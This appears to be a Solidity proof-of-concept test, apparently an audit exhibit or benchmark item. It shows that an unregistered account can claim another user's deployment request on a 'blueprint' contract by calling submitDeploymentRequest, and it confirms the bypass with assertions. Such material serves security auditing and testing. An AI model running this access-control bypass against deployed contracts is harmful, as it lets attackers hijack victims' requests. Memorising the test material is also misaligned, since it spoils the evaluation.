// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_108_L03_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xB0B);
        address attacker = address(0xBAD);
        _victim(victim);
        _attacker(attacker);

        bytes32 pid = bytes32(uint256(0x1234));
        vm.prank(victim);
        bytes32 requestID = blueprint.createProjectIDAndDeploymentRequest(
            pid, "base64Proposal", "https://server.example"
        );

        assertEq(blueprint.getWorkerPublicKey(attacker).length, 0, "attacker should be unregistered");

        bytes memory data = abi.encodeWithSelector(
            bytes4(keccak256("submitDeploymentRequest(bytes32,bytes32)")),
            pid,
            requestID
        );
        bool ok = _bypass("unregisteredWorkerClaimsRequest", address(blueprint), data);
        assertTrue(ok, "unregistered EOA could not claim request");

        (, address worker) = blueprint.requestDeploymentStatus(requestID);
        assertTrue(worker != address(0), "request not claimed");
        assertEq(blueprint.getWorkerPublicKey(worker).length, 0, "claimer was a registered worker");
    }
}
